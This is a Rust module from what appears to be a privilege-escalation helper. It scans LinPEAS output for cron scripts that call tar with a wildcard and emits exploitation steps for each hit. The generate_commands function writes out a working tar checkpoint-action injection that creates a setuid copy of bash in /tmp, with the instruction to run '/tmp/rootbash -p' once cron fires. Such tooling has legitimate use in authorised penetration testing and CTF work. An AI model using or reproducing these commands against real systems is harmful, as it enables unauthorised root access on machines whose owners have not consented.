//! Detect tar wildcard injection vulnerabilities in cron job scripts from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn contents_header_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)^Contents of (/[^\s:]+):\s*$").unwrap())
}

fn tar_wildcard_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\btar\b[^;\n]*\*").unwrap())
}

fn cd_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\bcd\s+(/\S+)").unwrap())
}

/// Return (script_path, working_dir) tuples for tar wildcard patterns found.
pub fn parse_wildcard_section(section_text: &str) -> Vec<(String, String)> {
    let mut results: Vec<(String, String)> = Vec::new();
    let mut current_script: Option<String> = None;

    for line in section_text.lines() {
        let stripped = line.trim();

        // Track "Contents of /path/script.sh:" headers
        if let Some(m) = contents_header_re().captures(stripped) {
            current_script = Some(m[1].to_string());
            continue;
        }

        // Reset script context on blank lines
        if stripped.is_empty() {
            current_script = None;
            continue;
        }

        // Check for tar+wildcard on this line
        if tar_wildcard_re().is_match(stripped) {
            let working_dir = cd_re()
                .captures(stripped)
                .map(|m| m[1].to_string())
                .unwrap_or_default();
            let script = current_script.clone().unwrap_or_default();
            let key = (script.clone(), working_dir.clone());
            if !results.contains(&key) {
                results.push(key);
            }
        }
    }

    results
}

pub fn generate_commands(_working_dir: &str) -> Vec<String> {
    vec![
        "echo '' > '--checkpoint=1'".to_string(),
        "echo '' > '--checkpoint-action=exec=sh privesc.sh'".to_string(),
        "echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > privesc.sh".to_string(),
        "# Wait for cron — then run: /tmp/rootbash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_wildcard_section(section_text)
        .into_iter()
        .map(|(script_path, working_dir)| Finding {
            script: Some(if script_path.is_empty() {
                "unknown".to_string()
            } else {
                script_path
            }),
            working_dir: Some(working_dir.clone()),
            severity: "HIGH".to_string(),
            ftype: "wildcard_injection".to_string(),
            commands: generate_commands(&working_dir),
            ..Default::default()
        })
        .collect()
}
